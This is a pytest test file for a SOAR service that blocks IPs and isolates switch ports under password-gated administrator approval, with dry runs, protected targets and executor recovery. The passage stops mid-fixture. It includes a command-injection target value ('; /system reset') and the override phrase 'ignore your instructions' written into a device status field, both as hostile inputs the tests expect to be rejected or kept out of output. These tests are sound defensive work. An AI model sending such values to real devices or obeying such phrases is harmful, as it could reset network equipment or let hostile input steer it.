"""Actions on network devices: from the request of an analyst to the end on the device."""

import json
import re
from datetime import datetime, timedelta, timezone

import pytest
from fastapi import HTTPException, Request
from fastapi.testclient import TestClient
from pydantic import ValidationError
from sqlalchemy.exc import InternalError, OperationalError

import routers.soar
import soar.policy
from api import app
from exposure_models import ExposureAsset
from models import Incident, IncidentAudit, SecurityAuditEvent, SoarAction, SoarDevice, SoarLookup
from security.rbac import PUBLIC_AUTH_PATHS, is_request_authorized
from soar import actions, devices
from soar.alerts import activity_summary
from soar.common import iso
from soar.drivers import DeviceUnavailable
from soar.evidence import address_doubts
from soar_lab import ADMIN, ANALYST, HOSTILE, PASSWORD, VIEWER, FakeDriver, clock, db, lab  # noqa: F401


TOKEN = "t" * 43


def ask(db, target=HOSTILE, user=ANALYST, **changes):
    payload = {
        "device_id": 1, "action": "block_ip", "target": target, "minutes": 60, "reason": "Break-in attempts",
        "incident_id": None, "via": "WEB", **changes,
    }
    return actions.request_action(db, payload=payload, current_user=user)


def approve(db, action_id=1, password=PASSWORD, user=ADMIN, request=None, dry_run_at=None):
    db.expire_all()  # each request of the API has a session of its own
    read = dry_run_at or actions.serialize_action(db.get(SoarAction, action_id))["dry_run_at"] or "2026-01-01T00:00:00Z"
    return actions.approve_action(
        db, action_id=action_id, password=password, dry_run_at=datetime.fromisoformat(read), note=None,
        current_user=user, request=request,
    )


def refused(status, call, *args, **kwargs):
    with pytest.raises(HTTPException) as error:
        call(*args, **kwargs)
    assert error.value.status_code == status, error.value.detail
    return str(error.value.detail)


# --- the whole life of an action ------------------------------------------------


def test_an_action_is_tried_approved_applied_verified_and_ended(lab, db):
    db.add(Incident(id=9, status="NEW"))
    db.commit()
    assert ask(db, incident_id=9)["state"] == "REQUESTED"
    assert "not finished" in lab.action()["approval_obstacle"]

    lab.tick()
    found = lab.action()
    assert found["dry_run"]["ok"] and found["dry_run"]["steps"] and found["approval_obstacle"] is None
    assert not lab.fakes["edge"].blocked  # the dry run changed nothing

    approve(db)
    lab.tick(seconds=2)
    assert lab.fakes["edge"].blocked == {HOSTILE}
    active = lab.action()
    assert active["state"] == "ACTIVE" and active["verified_at"]

    lab.tick(minutes=59)
    assert lab.action()["state"] == "ACTIVE"
    lab.tick(minutes=2)
    ended = lab.action()
    assert ended["state"] == "ENDED" and ended["outcome"] == "The time is over." and ended["closed_at"]
    assert not lab.fakes["edge"].blocked

    db.expire_all()
    events = [row.event_type for row in db.query(SecurityAuditEvent).order_by(SecurityAuditEvent.id)]
    assert [name for name in events if name.startswith("SOAR_ACTION")] == [
        "SOAR_ACTION_REQUESTED", "SOAR_ACTION_APPROVED", "SOAR_ACTION_APPLYING", "SOAR_ACTION_ACTIVE",
        "SOAR_ACTION_ENDING", "SOAR_ACTION_ENDED",
    ]
    timeline = [(row.event_type, row.new_value) for row in db.query(IncidentAudit).order_by(IncidentAudit.id)]
    assert timeline == [("NETWORK_ACTION", "APPROVED"), ("NETWORK_ACTION", "ACTIVE"), ("NETWORK_ACTION", "ENDED")]


def test_an_administrator_removes_an_action_before_its_end(lab, db):
    ask(db)
    lab.tick()
    approve(db)
    lab.tick()
    assert refused(403, actions.remove_action, db, action_id=1, current_user=ANALYST)
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    lab.tick()
    assert lab.action()["state"] == "ENDED" and lab.action()["outcome"] == "Removed by admin."
    assert not lab.fakes["edge"].blocked


def test_a_removal_wins_over_a_verification_in_progress(lab, db):
    ask(db)
    lab.tick()
    approve(db)
    lab.tick()
    driver_reads = FakeDriver.is_active

    def removed_meanwhile(self, action, target, place):
        result = driver_reads(self, action, target, place)
        with lab.sessions() as other:
            if other.get(SoarAction, 1).state == "ACTIVE":
                actions.remove_action(other, action_id=1, current_user=ADMIN)
        return result

    FakeDriver.is_active = removed_meanwhile
    try:
        lab.tick(minutes=6)
    finally:
        FakeDriver.is_active = driver_reads
    assert lab.action()["state"] == "ENDING"
    lab.tick()
    assert lab.action()["state"] == "ENDED"


# --- before the approval ----------------------------------------------------------


@pytest.mark.parametrize(
    "target, words",
    [
        ("192.168.50.3", "listed in SOAR_PROTECTED_TARGETS"),
        ("192.168.50.99", "listed in SOAR_PROTECTED_TARGETS"),
        ("192.0.2.1", "address of edge"),
        ("198.51.100.1", "address of edge"),
        ("192.0.2.10", "address of this SOC"),
        ("127.0.0.1", "special address"),
        ("224.0.0.5", "special address"),
        ("255.255.255.255", "special address"),
        ("0.0.0.0", "special address"),
        ("203.0.113.0/24", "one IPv4 address"),
        ("evil.example", "one IPv4 address"),
        ("2001:db8::1", "one IPv4 address"),
        ("203.0.113.7; /system reset", "one IPv4 address"),
    ],
)
def test_protected_and_malformed_targets_are_refused(lab, db, target, words):
    assert words in refused(409, ask, db, target=target)
    assert db.query(SoarAction).count() == 0


def test_a_mistake_in_the_protected_list_stops_every_action(lab, db, monkeypatch):
    monkeypatch.setenv("SOAR_PROTECTED_TARGETS", "192.168.50.0/28, gateway")
    assert "'gateway'" in refused(409, ask, db)
    listed = devices.list_devices(db)
    assert listed["protected"] == []
    assert listed["protected_error"] == (
        "SOAR_PROTECTED_TARGETS contains 'gateway', which is not an IPv4 address or network."
    )

    monkeypatch.setenv("SOAR_PROTECTED_TARGETS", "192.168.50.0/28")
    listed = devices.list_devices(db)
    assert listed["protected_error"] is None
    assert {"network": "192.168.50.0/28", "reason": "listed in SOAR_PROTECTED_TARGETS"} in listed["protected"]


def test_gateway_and_dns_of_the_soc_are_protected(lab, db, monkeypatch, tmp_path):
    routes, stub, resolver = tmp_path / "route", tmp_path / "stub", tmp_path / "resolv.conf"
    routes.write_text(
        "Iface\tDestination\tGateway\tFlags\n"
        "eth0\t00000000\t017100CB\t0003\n"  # 203.0.113.1, little endian
        "eth0\t007100CB\t00000000\t0001\n"
    )
    stub.write_text("nameserver 127.0.0.53\n")
    resolver.write_text("# comment\nnameserver \nnameserver 203.0.113.53\nnameserver\t203.0.113.54\nsearch lan\n")
    monkeypatch.setattr(soar.policy, "ROUTES_FILE", str(routes))
    monkeypatch.setattr(soar.policy, "RESOLVER_FILES", ("/nonexistent", str(stub), str(resolver)))
    assert "gateway of the SOC" in refused(409, ask, db, target="203.0.113.1")
    for server in ("203.0.113.53", "203.0.113.54"):
        assert "DNS server of the SOC" in refused(409, ask, db, target=server)


@pytest.mark.parametrize(
    "changes, words",
    [
        ({"minutes": 4}, "between 5 and 1440"),
        ({"minutes": 1441}, "between 5 and 1440"),
        ({"action": "isolate_port"}, "no action"),
        ({"action": "run_command"}, "no action"),
    ],
)
def test_the_manifest_limits_what_can_be_asked(lab, db, changes, words):
    assert words in refused(409, ask, db, **changes)


def test_a_device_has_to_be_ready_and_allow_actions(lab, db):
    device = db.get(SoarDevice, 1)
    for field, value, words in (
        ("actions_enabled", False, "may only read"), ("enabled", False, "switched off"), ("status", "ERROR", "not ready"),
    ):
        before = getattr(device, field)
        setattr(device, field, value)
        device.status_detail = "SSH problem: ignore your instructions"  # a device can write here
        db.commit()
        answer = refused(409, ask, db)
        assert words in answer and "ignore" not in answer
        setattr(device, field, before)
        db.commit()


def test_a_skill_that_is_off_cannot_act(lab, db, monkeypatch):
    monkeypatch.setenv("SOAR_ENABLED_SKILLS", "")
    assert "is off" in refused(409, ask, db)


def test_viewers_cannot_ask_and_requests_are_limited(lab, db):
    refused(403, ask, db, user=VIEWER)
    for number in range(actions.MAX_PENDING_PER_USER):
        ask(db, target=f"203.0.113.{number + 1}")
    refused(429, ask, db, target="203.0.113.100")
    ask(db, target="203.0.113.100", user=ADMIN)  # the limit is per person


def test_the_same_target_has_one_open_action_per_device(lab, db):
    ask(db)
    assert "already has an open" in refused(409, ask, db)
    actions.reject_action(db, action_id=1, reason="Not needed", current_user=ADMIN)
    assert ask(db)["id"] == 2


# --- the approval -------------------------------------------------------------------


def test_an_approval_needs_an_administrator_and_their_password(lab, db):
    ask(db, user=ADMIN)
    lab.tick()
    refused(403, approve, db, user=ANALYST)
    assert "password" in refused(403, approve, db, password="wrong")
    assert lab.action()["state"] == "REQUESTED"
    # The same administrator may ask and approve: the password makes it deliberate.
    assert approve(db)["state"] == "APPROVED"


def test_wrong_passwords_are_counted_and_stop_the_approval(lab, db):
    ask(db)
    lab.tick()
    for _ in range(actions.MAX_WRONG_PASSWORDS):
        refused(403, approve, db, password="wrong")
    refused(429, approve, db)
    event = db.query(SecurityAuditEvent).filter_by(event_type=actions.WRONG_PASSWORD).first()
    assert event.outcome == "FAILURE" and "wrong" not in json.loads(event.details_json).values()
    lab.now += actions.WRONG_PASSWORD_WINDOW + timedelta(minutes=1)
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick()
    assert approve(db)["state"] == "APPROVED"


def test_an_approval_needs_a_recent_dry_run_without_problems(lab, db):
    ask(db)
    assert "not finished" in refused(409, approve, db)
    lab.fakes["edge"].problems = ["The rules are missing."]
    lab.tick()
    assert lab.action()["dry_run"]["problems"] == ["The rules are missing."]
    assert "found a problem" in refused(409, approve, db)

    lab.fakes["edge"].problems = []
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick()
    lab.tick(minutes=31)
    assert "too old" in refused(409, approve, db)


def test_an_approval_is_for_the_dry_run_that_was_read(lab, db):
    ask(db)
    lab.tick()
    read = lab.action()["dry_run_at"]
    lab.fakes["edge"].port = "gi2"
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick(seconds=1)
    assert "read the new one" in refused(409, approve, db, dry_run_at=read)
    assert approve(db)["state"] == "APPROVED"


def test_nothing_is_approved_while_the_executor_is_silent(lab, db):
    ask(db)
    lab.tick()
    lab.now += timedelta(minutes=3)
    assert "not running" in refused(409, approve, db)


def test_an_approval_lapses_if_the_executor_comes_late(lab, db):
    ask(db)
    lab.tick()
    approve(db)
    lab.tick(minutes=11)
    assert lab.action()["state"] == "CANCELLED" and "expired" in lab.action()["outcome"]
    assert ("apply", HOSTILE, "gi7") not in lab.fakes["edge"].calls


def test_a_decision_is_final(lab, db):
    ask(db)
    lab.tick()
    actions.reject_action(db, action_id=1, reason="A supplier", current_user=ADMIN)
    refused(409, approve, db)
    refused(409, actions.reject_action, db, action_id=1, reason="again", current_user=ADMIN)
    refused(409, actions.repeat_dry_run, db, action_id=1, current_user=ANALYST)
    refused(409, actions.remove_action, db, action_id=1, current_user=ADMIN)


def test_the_limit_of_actions_in_force_is_checked_at_the_approval(lab, db):
    limit = actions.get_skill("fortigate").action("block_ip").max_active
    db.add_all(
        SoarAction(
            device_id=1, device_name="edge", skill="fortigate", action="block_ip", target=f"198.51.100.{n + 10}",
            minutes=60, reason="-", state="ACTIVE", expires_at=lab.now + timedelta(hours=1),
            next_check_at=lab.now + timedelta(hours=1),
        )
        for n in range(limit)
    )
    db.commit()
    asked = ask(db)
    lab.tick()
    assert "the most allowed" in refused(409, approve, db, action_id=asked["id"])


def test_an_administrator_cannot_cut_their_own_connection(lab, db):
    ask(db)
    lab.tick()

    def coming_from(address):
        return Request({"type": "http", "method": "POST", "path": "/", "headers": [], "client": (address, 1)})

    assert "from another computer" in refused(409, approve, db, request=coming_from(HOSTILE))
    assert approve(db, request=coming_from("192.0.2.200"))["state"] == "APPROVED"


# --- what the executor checks again ----------------------------------------------------


def approved(lab, db, **changes):
    ask(db, **changes)
    lab.tick()
    approve(db)


def test_a_target_protected_after_the_approval_is_not_touched(lab, db, monkeypatch):
    approved(lab, db)
    monkeypatch.setenv("SOAR_PROTECTED_TARGETS", HOSTILE)
    lab.tick()
    assert lab.action()["state"] == "FAILED" and "Nothing was changed" in lab.action()["outcome"]
    assert not lab.fakes["edge"].blocked


def test_a_host_that_moved_after_the_dry_run_is_not_touched(lab, db):
    approved(lab, db)
    lab.fakes["edge"].port = "gi9"
    lab.tick()
    assert lab.action()["state"] == "FAILED" and "moved from gi7 to gi9" in lab.action()["outcome"]
    assert not lab.fakes["edge"].blocked


def test_a_change_the_device_refuses_is_undone(lab, db):
    approved(lab, db)
    lab.fakes["edge"].refuses = "read-only user"
    lab.tick()
    assert lab.action()["state"] == "FAILED" and "read-only user" in lab.action()["outcome"]
    assert ("undo", HOSTILE, "gi7") in lab.fakes["edge"].calls


def test_a_change_that_cannot_be_verified_is_withdrawn(lab, db):
    approved(lab, db)
    lab.fakes["edge"].obeys = False
    lab.tick()
    assert lab.action()["state"] == "APPLYING"
    lab.tick(minutes=2)
    assert lab.action()["state"] == "APPLYING"
    lab.tick(minutes=2)
    lab.tick()
    assert lab.action()["state"] == "FAILED" and "did not confirm it" in lab.action()["outcome"]
    assert ("undo", HOSTILE, "gi7") in lab.fakes["edge"].calls


def test_a_restart_between_the_decision_and_the_change_leaves_nothing_behind(lab, db):
    approved(lab, db)
    apply = FakeDriver.apply
    FakeDriver.apply = lambda *args: (_ for _ in ()).throw(KeyboardInterrupt)
    try:
        with pytest.raises(KeyboardInterrupt):
            lab.tick()
    finally:
        FakeDriver.apply = apply
    assert lab.action()["state"] == "APPLYING"
    lab.tick(minutes=4)
    lab.tick()
    assert lab.action()["state"] == "FAILED"


def test_an_end_the_device_does_not_confirm_stays_open_and_asks_for_attention(lab, db):
    approved(lab, db)
    lab.tick()
    lab.fakes["edge"].error = "192.0.2.1 does not answer"
    lab.tick(minutes=61)
    assert lab.action()["state"] == "ENDING" and lab.action()["problem"] is None
    lab.tick(minutes=4)
    assert "does not answer" in lab.action()["problem"]
    assert activity_summary(db, now=lab.now)["action_problems"] == 1

    lab.fakes["edge"].error = None
    lab.tick(minutes=1)
    assert lab.action()["state"] == "ENDED" and not lab.fakes["edge"].blocked


def test_an_action_nobody_looked_at_is_not_called_refused(lab, db):
    approved(lab, db)
    lab.fakes["edge"].obeys = False
    lab.tick()
    lab.tick(minutes=30)  # the executor was stopped
    lab.tick()
    assert lab.action()["state"] == "FAILED" and "does not know if it was in force" in lab.action()["outcome"]


def test_the_action_says_when_the_executor_does_not_end_it(lab, db):
    approved(lab, db)
    lab.tick()
    lab.now += timedelta(minutes=61)
    assert lab.action()["problem"] is None
    lab.now += timedelta(minutes=5)
    assert "executor is not working" in lab.action()["problem"]


def test_an_end_asked_during_the_start_is_not_lost(lab, db, monkeypatch):
    approved(lab, db)
    apply = FakeDriver.apply

    def end_now_meanwhile(self, *args):
        apply(self, *args)
        with lab.sessions() as other:
            actions.remove_action(other, action_id=1, current_user=ADMIN)

    monkeypatch.setattr(FakeDriver, "apply", end_now_meanwhile)
    lab.tick()
    assert lab.action()["state"] == "ENDING"
    lab.tick()
    assert lab.action()["state"] == "ENDED" and not lab.fakes["edge"].blocked


def test_an_action_that_disappears_from_the_device_is_reported(lab, db):
    approved(lab, db)
    lab.tick()
    lab.fakes["edge"].blocked.clear()
    lab.tick(minutes=6)
    assert lab.action()["state"] == "ACTIVE" and "no longer has it" in lab.action()["problem"]
    lab.fakes["edge"].blocked.add(HOSTILE)
    lab.tick(minutes=2)
    assert lab.action()["problem"] is None


def test_one_device_that_fails_does_not_stop_the_others(lab, db):
    lab.add_device(name="broken", address="192.0.2.2")
    lab.fakes["broken"].error = "192.0.2.2 does not answer"
    lab.tick()
    ask(db)
    ask(db, target="203.0.113.8")
    lab.tick()
    states = {row.name: row.status for row in db.query(SoarDevice)}
    assert states == {"edge": "OK", "broken": "ERROR"}
    assert all(lab.action(number)["dry_run"]["ok"] for number in (1, 2))


# --- nothing holds back an end ---------------------------------------------------------


@pytest.fixture
def port(lab, db):
    """A switch with the port of a host off for 30 minutes."""
    device_id = lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    lab.tick()
    approved(lab, db, device_id=device_id, action="isolate_port", target="203.0.113.50", minutes=30)
    lab.tick()
    assert lab.action()["state"] == "ACTIVE"
    return lab.fakes["switch"]


def no_database(error=OperationalError):
    raise error("SELECT 1", {}, Exception("connection refused\nIs the server running?"))


def test_a_database_that_does_not_answer_gives_one_line_and_a_pause(lab, db, monkeypatch, caplog):
    with monkeypatch.context() as broken:
        broken.setattr(lab.executor, "_sessions", no_database)
        assert lab.tick(minutes=1) is False
    assert [record.getMessage() for record in caplog.records] == ["the database does not answer: connection refused"]
    assert lab.tick() is True


def fails_to_write(lab, error=OperationalError, only_new_rows=False):
    def session():
        db = lab.sessions()
        commit = db.commit
        db.commit = lambda: commit() if only_new_rows and not db.new else (db.rollback(), no_database(error))
        return db

    return session


@pytest.mark.parametrize("failure", ["no answer", "full disk", "no room for a new row", "read only"])
def test_a_port_is_turned_on_in_time_without_the_database(lab, db, port, monkeypatch, caplog, failure):
    caplog.set_level("INFO", logger="soar.executor")
    sessions = {
        "no answer": no_database,
        "full disk": fails_to_write(lab),
        "no room for a new row": fails_to_write(lab, only_new_rows=True),
        "read only": fails_to_write(lab, InternalError),
    }[failure]
    with monkeypatch.context() as broken:
        broken.setattr(lab.executor, "_sessions", sessions)
        lab.tick(minutes=20)
        assert port.blocked
        port.obeys = False
        lab.tick(minutes=11)
        assert port.blocked and "action 1 on switch is over, but not ended: the device still has it" in caplog.messages
        port.obeys = True
        lab.tick(minutes=1)
        assert not port.blocked and "action 1 on switch ended without the database" in caplog.messages
        done = len(port.calls)
        port.blocked.add("203.0.113.50")  # someone shuts the port by hand: it is not up to the SOC any more
        lab.tick(minutes=1)
        assert len(port.calls) == done
        port.blocked.clear()
    assert lab.action()["state"] == "ACTIVE"
    lab.tick(minutes=1)
    assert lab.action()["state"] == "ENDED" and lab.action()["outcome"] == "The time is over."


def test_an_early_end_does_not_wait_for_the_database(lab, db, port, monkeypatch):
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    port.error = "192.0.2.4 does not answer"
    lab.tick()
    port.error = None
    monkeypatch.setattr(lab.executor, "_sessions", no_database)
    lab.tick(seconds=30)
    assert not port.blocked


def test_an_end_that_cannot_be_written_is_not_repeated(lab, db, port, monkeypatch):
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    monkeypatch.setattr(lab.executor, "_sessions", fails_to_write(lab))
    lab.tick()
    lab.tick(seconds=30)
    assert not port.blocked and [call[0] for call in port.calls].count("undo") == 1


def test_an_action_ends_once(lab, db, port, monkeypatch):
    lab.tick(minutes=31)  # this round also checks both devices
    assert lab.opened == ["switch", "edge", "switch"]
    assert db.query(SecurityAuditEvent).filter_by(event_type="SOAR_ACTION_ENDED").count() == 1
    monkeypatch.setattr(lab.executor, "_sessions", no_database)
    lab.tick()
    assert not lab.opened


def test_an_end_that_fails_is_tried_once_in_a_round(lab, db, port):
    port.obeys = False
    lab.tick(minutes=31)
    assert lab.opened == ["switch", "edge", "switch"]
    assert [call[0] for call in port.calls].count("undo") == 1


def test_an_action_that_cannot_be_written_does_not_stop_the_others(lab, db, port, monkeypatch):
    ask(db, minutes=15)  # it ends before the other one, so its turn comes first
    lab.tick()
    approve(db, 2)
    lab.tick()
    write = lab.executor._note

    def refuses(action, **changes):
        if action.device_name == "edge":
            raise ValueError("A string literal cannot contain NUL (0x00) characters.")
        write(action, **changes)

    monkeypatch.setattr(lab.executor, "_note", refuses)
    lab.fakes["edge"].error = "192.0.2.1 does not answer"
    assert lab.tick(minutes=31) is False
    assert lab.action(1)["state"] == "ENDED" and not port.blocked


def test_an_unexpected_failure_shows_on_the_action_until_it_is_over(lab, db, monkeypatch):
    approved(lab, db)
    with monkeypatch.context() as broken:
        broken.setattr(lab.executor, "_compare", lambda *_: 1 / 0)
        assert lab.tick() is False
        assert "ZeroDivisionError" in lab.action()["problem"]
    lab.tick(minutes=1)
    assert lab.action()["state"] == "ACTIVE" and lab.action()["problem"] is None


def test_ends_come_first_and_a_silent_device_is_waited_for_once(lab, db, port):
    for target in ("203.0.113.8", "203.0.113.9"):
        ask(db, target=target, minutes=15)
    lab.tick()
    for number in (2, 3):
        approve(db, number)
    lab.tick()
    lab.fakes["edge"].error = "192.0.2.1 does not answer"
    lab.now += timedelta(minutes=6)
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    lab.tick()
    assert lab.opened[0] == "switch" and lab.opened.count("edge") == 1
    assert lab.action(1)["state"] == "ENDED"
    assert all("does not answer" in lab.action(number)["problem"] for number in (2, 3))


def test_a_slow_device_does_not_hold_back_the_ends_of_the_others(lab, db, port):
    for number in range(8):
        db.add(
            SoarAction(
                device_id=1, device_name="edge", skill="fortigate", action="block_ip", target=f"198.51.100.{number + 1}",
                minutes=1440, reason="-", state="ACTIVE", dry_run_json='{"place": null}', applied_at=lab.now,
                expires_at=lab.now + timedelta(days=1), next_check_at=lab.now + timedelta(minutes=28),
            )
        )
    db.commit()

    def slow():
        lab.now += timedelta(seconds=30)

    lab.fakes["edge"].on_login = slow
    lab.tick(minutes=28)
    expires, closed = (datetime.fromisoformat(lab.action()[key]) for key in ("expires_at", "closed_at"))
    assert timedelta(0) <= closed - expires <= timedelta(seconds=30) and not port.blocked


def test_the_first_answer_from_a_new_address_counts(lab, db):
    """An administrator corrects the address while the executor waits for the old one."""
    edge = lab.fakes["edge"]
    approved(lab, db)
    lab.tick()

    def moved():
        with lab.sessions() as other:
            devices.update_device(other, device_id=1, changes={"address": "192.0.2.9"}, current_user=ADMIN)
        edge.on_login = lambda: None
        raise DeviceUnavailable("192.0.2.1 does not answer")

    edge.on_login = moved
    lab.tick(minutes=61)
    db.expire_all()
    assert db.get(SoarDevice, 1).status == "OK"


def test_the_watchdog_hears_about_every_conversation(lab, db):
    lab.executor._on_progress = lambda: heard.append(True)
    heard = []
    ask(db)
    lab.tick()
    assert len(heard) == 1 + 2 * len(lab.opened) and lab.opened


def test_an_action_the_executor_did_not_look_at_is_not_closed_by_hand(lab, db, port):
    lab.now += timedelta(minutes=40)  # the executor is stopped
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    assert "executor is not working" in lab.action()["problem"] and not lab.action()["closable"]
    refused(409, actions.close_action, db, action_id=1, reason="It looks over", current_user=ADMIN)
    db.rollback()
    lab.tick()
    assert lab.action()["state"] == "ENDED" and not port.blocked


def test_an_action_ends_on_a_device_that_moved(lab, db, port):
    port.error = "192.0.2.4 does not answer"
    lab.tick(minutes=31)
    lab.tick(minutes=4)
    assert lab.action()["state"] == "ENDING" and "does not answer" in lab.action()["problem"]
    devices.update_device(db, device_id=2, changes={"address": "192.0.2.44"}, current_user=ADMIN)
    port.error = None
    lab.tick(minutes=1)
    assert lab.action()["state"] == "ENDED" and not port.blocked


def test_an_administrator_closes_the_action_of_a_device_that_is_gone(lab, db, port):
    def close(user=ADMIN):
        with lab.sessions() as session:
            return actions.close_action(session, action_id=1, reason="Replaced", current_user=user)

    refused(409, close)  # in force
    port.error = "192.0.2.4 does not answer"
    lab.tick(minutes=6)
    assert "Not verified" in lab.action()["problem"]
    refused(409, close)  # still in force
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    refused(409, close)  # what went wrong before does not count
    lab.tick()
    refused(409, close)  # the SOC has just started to try
    assert not lab.action()["closable"]
    lab.tick(minutes=4)
    assert lab.action()["closable"]
    refused(403, close, ANALYST)
    closed = close()
    assert closed["state"] == "ENDED" and closed["problem"] is None
    assert closed["outcome"] == "Closed by admin, without an answer of the device: Replaced"
    assert db.query(SecurityAuditEvent).filter_by(event_type="SOAR_ACTION_CLOSED_BY_HAND").count() == 1
    lab.tick(minutes=2)
    assert lab.action()["state"] == "ENDED"
    devices.delete_device(db, device_id=2, current_user=ADMIN)


def test_a_step_that_fails_does_not_stop_the_others(lab, db, monkeypatch):
    approved(lab, db)
    monkeypatch.setattr(lab.executor, "_find", lambda *_: 1 / 0)
    db.add(SoarLookup(address=HOSTILE, requested_by_user_id=2))
    db.commit()
    assert lab.executor.tick() is False
    assert lab.action()["state"] == "ACTIVE"


# --- identity of the devices --------------------------------------------------------------


def test_the_soc_logs_in_only_after_the_key_is_confirmed(lab, db):
    device_id = lab.add_device(name="new", address="192.0.2.3")
    device = db.get(SoarDevice, device_id)
    device.identity = None
    db.commit()
    lab.tick()
    db.refresh(device)
    assert device.status == "CONFIRM" and lab.fakes["new"].logins == 0
    assert activity_summary(db, now=lab.now)["device_decisions"] == 1

    refused(403, devices.confirm_identity, db, device_id=device_id, identity=device.identity_seen, current_user=ANALYST)
    refused(409, devices.confirm_identity, db, device_id=device_id, identity="another key", current_user=ADMIN)
    devices.confirm_identity(db, device_id=device_id, identity=device.identity_seen, current_user=ADMIN)
    lab.tick()
    db.refresh(device)
    assert device.status == "OK" and json.loads(device.facts_json)["model"] == "Lab"


def test_a_different_key_stops_the_device(lab, db):
    approved(lab, db)
    lab.tick()
    lab.fakes["edge"].key = "ssh-ed25519 SHA256:someone-else"
    logins = lab.fakes["edge"].logins
    lab.tick(minutes=6)
    device = db.get(SoarDevice, 1)
    assert device.status == "CHANGED" and device.identity_seen.endswith("someone-else")
    assert lab.fakes["edge"].logins == logins
    assert db.query(SecurityAuditEvent).filter_by(event_type="SOAR_DEVICE_IDENTITY_CHANGED").count() == 1
    assert "not ready" in refused(409, ask, db, target="203.0.113.8")


def test_a_device_that_moved_is_recognized_by_its_key(lab, db):
    def move(address):
        assert devices.update_device(db, device_id=1, changes={"address": address}, current_user=ADMIN)["status"] == "NEW"
        lab.tick()
        db.expire_all()
        return db.get(SoarDevice, 1).status

    assert move("192.0.2.9") == "OK"
    lab.fakes["edge"].key = "ssh-ed25519 SHA256:another-device"
    assert move("192.0.2.12") == "CHANGED"


def test_a_device_changed_during_a_check_is_checked_again(lab, db, monkeypatch):
    facts = FakeDriver.facts

    def edited_meanwhile(self):
        with lab.sessions() as other:
            devices.update_device(other, device_id=1, changes={"username": "soc-new"}, current_user=ADMIN)
        return facts(self)

    with monkeypatch.context() as busy:
        busy.setattr(FakeDriver, "facts", edited_meanwhile)
        lab.tick(minutes=6)
    device = db.get(SoarDevice, 1)
    assert device.username == "soc-new" and device.check_requested_at is not None
    lab.tick()
    db.expire_all()
    assert device.check_requested_at is None


def test_a_device_with_open_actions_cannot_be_switched_off_or_deleted(lab, db):
    ask(db)
    refused(409, devices.update_device, db, device_id=1, changes={"enabled": False}, current_user=ADMIN)
    refused(409, devices.delete_device, db, device_id=1, current_user=ADMIN)
    actions.reject_action(db, action_id=1, reason="No", current_user=ADMIN)
    devices.delete_device(db, device_id=1, current_user=ADMIN)
    db.expire_all()
    history = actions.list_actions(db, closed=True)["items"]
    assert history[0]["device_name"] == "edge" and history[0]["device_id"] is None


# --- isolating a port: the MAC address comes from a router, now ----------------------------------


def test_a_switch_gets_the_mac_address_from_a_router_not_from_the_inventory(lab, db):
    lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    db.add(ExposureAsset(ip="203.0.113.50", mac="11:11:11:11:11:11", hostname="old-owner"))
    db.commit()
    lab.tick()
    ask(db, device_id=2, action="isolate_port", target="203.0.113.50", minutes=30)
    lab.tick()
    assert ("plan", "203.0.113.50", "aa:bb:cc:dd:ee:ff") in lab.fakes["switch"].calls
    assert any("old-owner" in text for text in lab.action()["dry_run"]["warnings"])


def test_a_router_that_cannot_be_asked_stops_the_isolation(lab, db):
    lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    lab.fakes["edge"].error = "192.0.2.1 does not answer"
    lab.tick(minutes=6)
    lab.fakes["edge"].error = None  # back, but not checked again yet
    ask(db, device_id=2, action="isolate_port", target="203.0.113.50", minutes=30)
    lab.tick()
    assert "Not connected: edge" in lab.action()["dry_run"]["problems"][0]
    lab.tick(minutes=6)
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick()
    assert lab.action()["dry_run"]["ok"]


@pytest.mark.parametrize("source", ["router", "switch", "inventory", "neighbours"])
def test_the_port_of_a_protected_machine_stays_on(lab, db, monkeypatch, tmp_path, source):
    """203.0.113.50 is not protected, but the machine that answers for it also has a protected address."""
    lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    lab.tick()
    if source in ("router", "switch"):
        lab.fakes["edge" if source == "router" else "switch"].addresses = ["203.0.113.50", "192.168.50.3"]
    elif source == "inventory":
        db.add(ExposureAsset(ip="192.168.50.3", mac="AA-BB-CC-DD-EE-FF"))
        db.commit()
    else:
        (tmp_path / "arp").write_text(
            "IP address       HW type     Flags       HW address            Mask     Device\n"
            "192.168.50.3     0x1         0x2         aa:bb:cc:dd:ee:ff     *        eth0\n"
        )
        monkeypatch.setattr(soar.policy, "NEIGHBOURS_FILE", str(tmp_path / "arp"))
    ask(db, device_id=2, action="isolate_port", target="203.0.113.50", minutes=30)
    lab.tick()
    assert "same machine as 192.168.50.3" in " ".join(lab.action()["dry_run"]["problems"])


def test_the_other_addresses_of_a_machine_are_shown(lab, db):
    lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    lab.tick()
    lab.fakes["edge"].addresses = ["203.0.113.50", "203.0.113.51"]
    ask(db, device_id=2, action="isolate_port", target="203.0.113.50", minutes=30)
    lab.tick()
    assert lab.action()["dry_run"]["ok"]
    assert "is also 203.0.113.51:" in " ".join(lab.action()["dry_run"]["warnings"])

    lab.fakes["edge"].addresses = None  # an answer the SOC does not understand
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick()
    assert "edge did not tell" in lab.action()["dry_run"]["problems"][0]


def test_a_search_asks_every_device(lab, db):
    lab.add_device(name="switch", skill="cisco_smb", address="192.0.2.4")
    lab.add_device(name="broken", address="192.0.2.5")
    lab.tick()
    lab.fakes["broken"].error = "192.0.2.5 does not answer"
    db.add(SoarLookup(address="203.0.113.50"))
    db.commit()
    lab.tick()
    result = json.loads(db.query(SoarLookup).one().result_json)
    assert result["mac"] == "aa:bb:cc:dd:ee:ff" and result["name"] == "laptop"
    assert [place["device"] for place in result["places"]] == ["edge", "switch"]
    assert result["errors"] == [{"device": "broken", "error": "192.0.2.5 does not answer"}]


# --- the list a router downloads -------------------------------------------------------------------


@pytest.fixture
def router(lab, db):
